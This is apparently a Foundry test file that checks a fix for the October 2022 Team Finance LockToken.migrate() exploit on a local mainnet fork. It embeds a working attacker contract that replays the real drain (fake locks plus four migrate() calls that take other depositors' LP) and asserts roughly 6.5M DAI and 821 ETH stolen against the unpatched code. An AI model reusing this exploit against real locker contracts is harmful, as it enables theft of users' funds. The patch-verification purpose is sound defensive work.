// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Team Finance (Oct 2022) LockToken.migrate() drain.
//
// The fix (patch/fix.diff): LockToken.migrate() requires
//   params.pair == lockedToken[_id].tokenAddress
//   params.liquidityToMigrate == lockedToken[_id].tokenAmount
// so a deposit can only migrate its own LP, and all of it. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/LockToken.sol) compiled
// with the on-chain implementation's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode. It is etched over the exploit-time implementation behind the
// LockToken proxy.
//
// Run: _shared/run_poc.sh 2022-10-TeamFinance_exp --match-path test/TeamFinance_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IUniswapV2PairLike {
    function getReserves() external view returns (uint112, uint112, uint32);
    function mint(address to) external returns (uint256);
    function token0() external view returns (address);
}

interface IERC721Like {
    function ownerOf(uint256) external view returns (address);
}

interface IV3MigratorP {
    struct MigrateParams {
        address pair;
        uint256 liquidityToMigrate;
        uint8 percentageToMigrate;
        address token0;
        address token1;
        uint24 fee;
        int24 tickLower;
        int24 tickUpper;
        uint256 amount0Min;
        uint256 amount1Min;
        address recipient;
        uint256 deadline;
        bool refundAsETH;
    }
}

interface ILockTokenP {
    function migrate(
        uint256 _id,
        IV3MigratorP.MigrateParams calldata params,
        bool noLiquidity,
        uint160 sqrtPriceX96,
        bool _mintNFT
    ) external payable;

    function lockToken(
        address _tokenAddress,
        address _withdrawalAddress,
        uint256 _amount,
        uint256 _unlockTime,
        bool _mintNFT
    ) external payable returns (uint256 _id);

    function extendLockDuration(uint256 _id, uint256 _unlockTime) external;

    function lockedToken(uint256)
        external
        view
        returns (address tokenAddress, address withdrawalAddress, uint256 tokenAmount, uint256 unlockTime, bool withdrawn);

    function lockedNFTs(uint256)
        external
        view
        returns (
            address tokenAddress,
            address withdrawalAddress,
            uint256 tokenAmount,
            uint256 unlockTime,
            bool withdrawn,
            uint256 tokenId
        );

    function depositId() external view returns (uint256);
}

interface ICurvePoolP {
    function exchange(int128 i, int128 j, uint256 dx, uint256 min_dy) external;
}

address constant LOCK_PROXY = 0xE2fE530C047f2d85298b07D9333C05737f1435fB;
address constant LOCK_IMPL = 0x48D118C9185e4dBAFE7f3813F8F29EC8a6248359; // exploit-time implementation
address constant NPM = 0xC36442b4a4522E871399CD717aBDD847Ab11FE88; // Uniswap V3 NonfungiblePositionManager

address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
address constant DAI = 0x6B175474E89094C44Da98b954EedeAC495271d0F;
address constant CAW = 0xf3b9569F82B18aEf890De263B84189bd33EBe452;
address constant TSUKA = 0xc5fB36dd2fb59d3B98dEfF88425a3F425Ee469eD;
address constant KNDX = 0x2d4ABfDcD1385951DF4317f9F3463fB11b9A31DF; // the attacker's worthless token

address constant FEG_WETH = 0x854373387E41371Ac6E307A1F29603c6Fa10D872;
address constant USDC_CAW = 0x7a809081f991eCfe0aB2727C7E90D2Ad7c2E411E;
address constant USDC_TSUKA = 0x67CeA36eEB36Ace126A3Ca6E21405258130CF33C;
address constant KNDX_WETH = 0x9267C29e4f517cE9f6d603a15B50Aa47cE32278D;

/// The attack from test/TeamFinance_exp.sol (preWorks + testExploit), moved into its own
/// contract so it can run against both versions. Same locks, same four migrate() calls.
contract TeamFinanceAttacker {
    uint160 constant newPriceX96 = 79_210_883_607_084_793_911_461_085_816;
    uint256[4] private lockIds;

    function run() external payable {
        uint256 _unlockTime = block.timestamp + 5;
        for (uint256 i; i < 4; ++i) {
            lockIds[i] = ILockTokenP(LOCK_PROXY).lockToken{value: 0.5 ether}(
                KNDX, address(this), 1_000_000_000, _unlockTime, false
            );
        }
        for (uint256 i; i < 4; ++i) {
            ILockTokenP(LOCK_PROXY).extendLockDuration(lockIds[i], _unlockTime + 40_000);
        }

        _migrate(lockIds[0], FEG_WETH, KNDX, WETH);
        _migrate(lockIds[1], USDC_CAW, USDC, CAW);
        _swapUsdcToDai();
        _migrate(lockIds[2], USDC_TSUKA, USDC, TSUKA);
        _swapUsdcToDai();
        _migrate(lockIds[3], KNDX_WETH, KNDX, WETH);
    }

    function _migrate(uint256 id, address pair, address token0, address token1) internal {
        IV3MigratorP.MigrateParams memory parms = IV3MigratorP.MigrateParams({
            pair: pair,
            liquidityToMigrate: IERC20Like(pair).balanceOf(LOCK_PROXY), // the locker's whole LP balance
            percentageToMigrate: 1,
            token0: token0,
            token1: token1,
            fee: 500,
            tickLower: -100,
            tickUpper: 100,
            amount0Min: 0,
            amount1Min: 0,
            recipient: address(this),
            deadline: block.timestamp,
            refundAsETH: true
        });
        ILockTokenP(LOCK_PROXY).migrate(id, parms, true, newPriceX96, false);
    }

    function _swapUsdcToDai() internal {
        address curve_3pool = 0xbEbc44782C7dB0a1A60Cb6fe97d0b483032FF1C7;
        uint256 bal = IERC20Like(USDC).balanceOf(address(this));
        if (bal == 0) return;
        IERC20Like(USDC).approve(curve_3pool, type(uint256).max);
        ICurvePoolP(curve_3pool).exchange(1, 0, bal, bal / 100 * 98);
    }

    receive() external payable {}
}

contract TeamFinancePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x48d118c9185e4dbafe7f3813f8f29ec8a6248359.hex";
    address[4] victims = [FEG_WETH, USDC_CAW, USDC_TSUKA, KNDX_WETH];

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 15_837_893);
        vm.label(LOCK_PROXY, "LockToken proxy");
        vm.label(LOCK_IMPL, "LockToken impl");
        vm.label(USDC_CAW, "USDC/CAW pair");
        // anvil_state.json (the fork state run_poc.sh serves) holds a one-byte "0x00" code
        // stub at the three Uniswap V3 pool addresses the attack creates (KNDX/WETH,
        // USDC/CAW, USDC/TSUKA at 0.05%), so createPool() hits CreateCollision and the
        // original testExploit() fails in this harness. Clear the stubs: at the fork block
        // these pools do not exist yet (nonce 0, no storage). This touches neither LockToken
        // nor any victim balance.
        vm.etch(0xEB2423fBeb5d94Cd83136A74341a39a2487Fb3cb, "");
        vm.etch(0x6329B0d3fF592B7D492bb3dB25E2a0A3cFE903De, "");
        vm.etch(0x18E05c519a1f6f1B5844d60c282c544CebF651b1, "");
    }

    function _applyPatch() internal {
        vm.etch(LOCK_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _lockedLP() internal view returns (uint256[4] memory bals) {
        for (uint256 i; i < 4; ++i) {
            bals[i] = IERC20Like(victims[i]).balanceOf(LOCK_PROXY);
        }
    }

    /// Control: on the original implementation the same attack burns the locker's LP of all
    /// four pairs and the refunds land on the attacker.
    function test_vulnerable_exploitDrainsLockedLP() public {
        uint256[4] memory before = _lockedLP();
        TeamFinanceAttacker attacker = new TeamFinanceAttacker();
        vm.deal(address(this), 3 ether);
        attacker.run{value: 3 ether}();
        uint256[4] memory afterBals = _lockedLP();
        for (uint256 i; i < 4; ++i) {
            assertGt(before[i], 0, "locker held LP of the victim pair");
            assertEq(afterBals[i], 0, "vulnerable: all locked LP of the pair burned");
        }
        emit log_named_decimal_uint("vulnerable: attacker DAI", IERC20Like(DAI).balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker ETH", address(attacker).balance, 18);
        emit log_named_decimal_uint("vulnerable: attacker CAW", IERC20Like(CAW).balanceOf(address(attacker)), 18);
        assertGt(IERC20Like(DAI).balanceOf(address(attacker)), 6_500_000e18, "vulnerable: ~6.54M DAI stolen");
        assertGt(address(attacker).balance, 800 ether, "vulnerable: ~821 ETH stolen");
    }

    /// The patched implementation: the same attack reverts on the first migrate() and the
    /// locker keeps every victim pair's LP.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256[4] memory before = _lockedLP();
        TeamFinanceAttacker attacker = new TeamFinanceAttacker();
        vm.deal(address(this), 3 ether);
        vm.expectRevert(bytes("Pair does not match deposit"));
        attacker.run{value: 3 ether}();
        uint256[4] memory afterBals = _lockedLP();
        for (uint256 i; i < 4; ++i) {
            emit log_named_uint("patched: locker LP of victim pair", afterBals[i]);
            assertEq(afterBals[i], before[i], "patched: locked LP untouched");
        }
        assertEq(IERC20Like(DAI).balanceOf(address(attacker)), 0, "patched: no DAI");
        assertEq(IERC20Like(CAW).balanceOf(address(attacker)), 0, "patched: no CAW");
        assertEq(address(attacker).balance, 0, "patched: no ETH");
    }

    // ---- honest-user flow ------------------------------------------------------------

    /// An LP holder adds liquidity to the USDC/CAW pair and locks the LP tokens.
    function _lockOwnUsdcCawLP(address user) internal returns (uint256 id, uint256 lp) {
        (uint112 r0, uint112 r1,) = IUniswapV2PairLike(USDC_CAW).getReserves(); // token0 = USDC, token1 = CAW
        uint256 usdcIn = 10_000e6;
        uint256 cawIn = usdcIn * uint256(r1) / uint256(r0);
        deal(USDC, user, usdcIn);
        deal(CAW, user, cawIn);
        vm.deal(user, 1 ether);
        vm.startPrank(user);
        IERC20Like(USDC).transfer(USDC_CAW, usdcIn);
        IERC20Like(CAW).transfer(USDC_CAW, cawIn);
        lp = IUniswapV2PairLike(USDC_CAW).mint(user);
        IERC20Like(USDC_CAW).approve(LOCK_PROXY, lp);
        id = ILockTokenP(LOCK_PROXY).lockToken{value: 0.5 ether}(USDC_CAW, user, lp, block.timestamp + 30 days, false);
        vm.stopPrank();
    }

    function _params(uint256 liquidity, address recipient) internal view returns (IV3MigratorP.MigrateParams memory) {
        return IV3MigratorP.MigrateParams({
            pair: USDC_CAW,
            liquidityToMigrate: liquidity,
            percentageToMigrate: 100,
            token0: USDC,
            token1: CAW,
            fee: 500,
            tickLower: -887_270,
            tickUpper: 887_270,
            amount0Min: 0,
            amount1Min: 0,
            recipient: recipient,
            deadline: block.timestamp,
            refundAsETH: false
        });
    }

    /// V3 pool price matching the V2 reserves: sqrt(r1 / r0) * 2^96.
    function _v2SqrtPriceX96() internal view returns (uint160) {
        (uint112 r0, uint112 r1,) = IUniswapV2PairLike(USDC_CAW).getReserves();
        return uint160(_sqrt(uint256(r1) * 2 ** 64 / uint256(r0)) * 2 ** 64);
    }

    function _sqrt(uint256 x) internal pure returns (uint256 y) {
        if (x == 0) return 0;
        uint256 z = (x + 1) / 2;
        y = x;
        while (z < y) {
            y = z;
            z = (x / z + z) / 2;
        }
    }

    /// The patch keeps the feature: a lock owner migrates their own locked V2 LP into a V3
    /// position that stays locked for them; the LP the locker holds for others is untouched.
    function test_patched_ownerMigratesOwnLockedLP() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 othersLP = IERC20Like(USDC_CAW).balanceOf(LOCK_PROXY);
        (uint256 id, uint256 lp) = _lockOwnUsdcCawLP(alice);
        assertEq(IERC20Like(USDC_CAW).balanceOf(LOCK_PROXY), othersLP + lp);

        IV3MigratorP.MigrateParams memory p = _params(lp, LOCK_PROXY);
        uint160 price = _v2SqrtPriceX96();
        vm.prank(alice);
        ILockTokenP(LOCK_PROXY).migrate(id, p, true, price, false);

        (,,,, bool withdrawn) = ILockTokenP(LOCK_PROXY).lockedToken(id);
        assertTrue(withdrawn, "old ERC20 deposit retired");
        uint256 newId = ILockTokenP(LOCK_PROXY).depositId();
        (address nftToken, address owner,,,, uint256 tokenId) = ILockTokenP(LOCK_PROXY).lockedNFTs(newId);
        assertEq(nftToken, NPM, "new deposit is a V3 position");
        assertEq(owner, alice, "locked for alice");
        assertEq(IERC721Like(NPM).ownerOf(tokenId), LOCK_PROXY, "V3 NFT held by the locker");
        assertEq(IERC20Like(USDC_CAW).balanceOf(LOCK_PROXY), othersLP, "only alice's LP was migrated");
        emit log_named_uint("patched: alice migrated LP", lp);
        emit log_named_uint("patched: new V3 position id", tokenId);
    }

    /// The amount binding: a small lock of the same LP token cannot migrate the locker's
    /// whole balance of it (the variant that a pair-only check would still allow).
    function test_patched_smallLockCannotMigrateOthersLP() public {
        _applyPatch();
        address mallory = makeAddr("mallory");
        uint256 othersLP = IERC20Like(USDC_CAW).balanceOf(LOCK_PROXY);
        (uint256 id, uint256 lp) = _lockOwnUsdcCawLP(mallory);

        IV3MigratorP.MigrateParams memory p = _params(othersLP + lp, mallory); // pair matches, amount does not
        uint160 price = _v2SqrtPriceX96();
        vm.prank(mallory);
        vm.expectRevert(bytes("Amount does not match deposit"));
        ILockTokenP(LOCK_PROXY).migrate(id, p, true, price, false);
        assertEq(IERC20Like(USDC_CAW).balanceOf(LOCK_PROXY), othersLP + lp, "locker keeps all LP");
    }
}
